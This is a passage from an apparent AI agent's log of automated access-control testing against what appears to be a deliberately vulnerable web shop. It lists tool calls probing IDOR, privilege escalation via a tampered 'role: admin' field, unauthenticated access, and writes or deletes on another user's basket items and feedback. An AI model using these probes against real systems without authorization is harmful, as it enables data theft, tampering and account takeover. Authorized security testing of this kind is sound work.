* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "UserId", "path_template": "/v1/userinfo", "target_owner": "user_b"}`
### Step 11 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/SecurityAnswers", "method": "POST", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/SecurityQuestions", "method": "POST", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/admin", "method": "POST", "param_name": "role", "tampered_value": "admin"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/admin/application-configuration", "method": "POST", "param_name": "role", "tampered_value": "admin"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/admin/application-version", "method": "POST", "param_name": "role", "tampered_value": "admin"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/saveLoginIp", "method": "POST", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/wallet/balance", "method": "POST", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/web3/submitKey", "method": "POST", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/web3/walletExploitAddress", "method": "POST", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/web3/walletNFTVerify", "method": "POST", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/v2/auth", "method": "POST", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/v3/migrating-from-2-x-to-3-0", "method": "POST", "param_name": "UserId", "tampered_value": 3}`
### Step 12 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/SecurityAnswers", "method": "PATCH", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/SecurityQuestions", "method": "PATCH", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/admin", "method": "PATCH", "param_name": "role", "tampered_value": "admin"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/admin/application-configuration", "method": "PATCH", "param_name": "role", "tampered_value": "admin"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/admin/application-version", "method": "PATCH", "param_name": "role", "tampered_value": "admin"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/saveLoginIp", "method": "PATCH", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/wallet/balance", "method": "PATCH", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/web3/submitKey", "method": "PATCH", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/web3/walletExploitAddress", "method": "PATCH", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/rest/web3/walletNFTVerify", "method": "PATCH", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/v2/auth", "method": "PATCH", "param_name": "UserId", "tampered_value": 3}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/v3/migrating-from-2-x-to-3-0", "method": "PATCH", "param_name": "UserId", "tampered_value": 3}`
### Step 13 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/rest/deluxe-membership", "acting_user": "user_a", "target_owner": "user_b", "object_id": 3, "param_name": "UserId", "method": "POST", "payload": {"UserId": 3, "deluxeToken": "test-deluxe-token"}}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/rest/deluxe-membership", "acting_user": "user_a", "target_owner": "user_b", "object_id": 3, "param_name": "UserId", "method": "PATCH", "payload": {"UserId": 3, "deluxeToken": "test-deluxe-token"}}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Deliverys/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 2, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Hints/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 2, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Products/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 2, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Quantitys/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 2, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/order-history/orders", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/products/reviews", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/track-order", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/user", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/user/authentication-details", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/user/change-password", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/captcha", "is_intended_public": true, "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/products/search", "is_intended_public": true, "method": "GET"}`
### Step 14 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/user/data-export", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/user/erasure-request", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/user/security-question", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/user/whoami", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/v1/userinfo", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/Cards", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/user/data-export", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/user/erasure-request", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/user/security-question", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/user/whoami", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/v1/userinfo", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/api/Cards", "method": "GET"}`
### Step 15 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/Feedbacks", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/SecurityAnswers", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/SecurityQuestions", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/admin", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/admin/application-configuration", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/admin/application-version", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/api/Feedbacks", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/api/SecurityAnswers", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/api/SecurityQuestions", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/admin/application-version", "method": "GET"}`
### Step 16 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/saveLoginIp", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/wallet/balance", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/web3/submitKey", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/web3/walletExploitAddress", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/web3/walletNFTVerify", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/v2/auth", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/saveLoginIp", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/wallet/balance", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/web3/submitKey", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/web3/walletExploitAddress", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/web3/walletNFTVerify", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/v2/auth", "method": "GET"}`
### Step 17 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/v3/migrating-from-2-x-to-3-0", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/v3/migrating-from-2-x-to-3-0", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/user/login", "method": "GET", "is_intended_public": true}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/user/reset-password", "method": "GET", "is_intended_public": true}`
### Step 18 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Cards/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 1, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Deliverys/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 1, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Addresses/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 1, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/rest/basket/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 1, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/memories", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/admin/application-configuration", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"endpoint_path": "/api/Feedbacks", "acting_user": "user_a", "param_name": "UserId", "tampered_value": 1, "method": "POST", "payload": {"comment": "qa-segregation-probe", "rating": 4}}`
### Step 19 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/BasketItems/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 1, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/BasketItems/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 1, "param_name": "id", "method": "PUT", "payload": {"quantity": 42}}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Complaints/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 1, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Recycles/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 1, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/Users", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"endpoint_path": "/api/BasketItems", "acting_user": "user_a", "param_name": "BasketId", "tampered_value": 2, "method": "POST", "payload": {"ProductId": 1, "quantity": 1}}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/rest/order-history/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 2, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"endpoint_path": "/api/Feedbacks", "acting_user": "user_a", "param_name": "UserId", "tampered_value": 2, "method": "POST", "payload": {"comment": "qa-probe-2", "rating": 5, "captchaId": 0, "captcha": "0"}}`
### Step 20 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Users/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/PrivacyRequests", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/Users", "method": "POST", "param_name": "role", "payload": {"email": "qa.probe.aa@local.test", "password": "QaPassw0rd!23", "passwordRepeat": "QaPassw0rd!23", "securityQuestion": {"id": 1, "question": "Your eldest siblings middle name?"}, "securityAnswer": "qa"}, "tampered_value": "admin"}`
* **Invoked Tool**: `test_response_consistency` with args `{"acting_user": "user_a", "other_object_id": 2, "own_object_id": 1, "param_name": "id", "path_template": "/rest/basket/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/api/Users", "is_intended_public": false, "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/order-history", "is_intended_public": false, "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/PrivacyRequests/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/user/whoami", "low_priv_user": "user_a", "method": "GET"}`
### Step 21 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Quantitys/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Cards/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Addresss/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Deliverys/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/SecurityAnswers/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Wallets/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Orders/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/SecurityQuestions", "low_priv_user": "user_a", "method": "GET"}`
### Step 22 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/BasketItems/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Feedbacks/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Complaints/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Recycles/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/rest/order-history/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/rest/user/authentication-details/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/admin/application-configuration", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/Recycles", "low_priv_user": "user_a", "method": "GET"}`
### Step 23 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Users/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Baskets/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/PrivacyRequests/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Quantitys/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/Users", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/PrivacyRequests", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/Addresss", "method": "POST", "param_name": "UserId", "tampered_value": 2, "payload": {"fullName": "QA Probe", "mobileNum": 4917000002, "zipCode": "25436", "streetAddress": "QA Probe St", "city": "QA City", "state": "Schleswig-Holstein", "country": "Germany"}}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/BasketItems", "method": "POST", "param_name": "BasketId", "tampered_value": 2, "payload": {"ProductId": 1, "quantity": 1}}`
### Step 24 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Cards/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/SecurityAnswers/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Addresss/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 4, "param_name": "id", "path_template": "/api/BasketItems/{id}", "payload": {"quantity": 99}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 4, "param_name": "id", "path_template": "/api/Feedbacks/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/api/Users", "is_intended_public": false, "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/basket/2", "is_intended_public": false, "method": "GET"}`
* **Invoked Tool**: `test_response_consistency` with args `{"acting_user": "user_a", "method": "GET", "other_object_id": 4, "own_object_id": 1, "param_name": "id", "path_template": "/api/BasketItems/{id}", "target_owner": "user_b"}`
### Step 25 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/rest/basket/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Recycles/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 2, "param_name": "id", "path_template": "/api/Complaints/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/Recycles", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/user/authentication-details", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/Users/2", "method": "PUT", "param_name": "role", "payload": {"email": "user_b@juice-sh.op"}, "tampered_value": "admin"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/Complaints", "method": "POST", "param_name": "UserId", "payload": {"message": "QA access-control probe"}, "tampered_value": 2}`
* **Invoked Tool**: `test_response_consistency` with args `{"acting_user": "user_a", "method": "GET", "other_object_id": 3, "own_object_id": 1, "param_name": "id", "path_template": "/api/Addresss/{id}", "target_owner": "user_b"}`
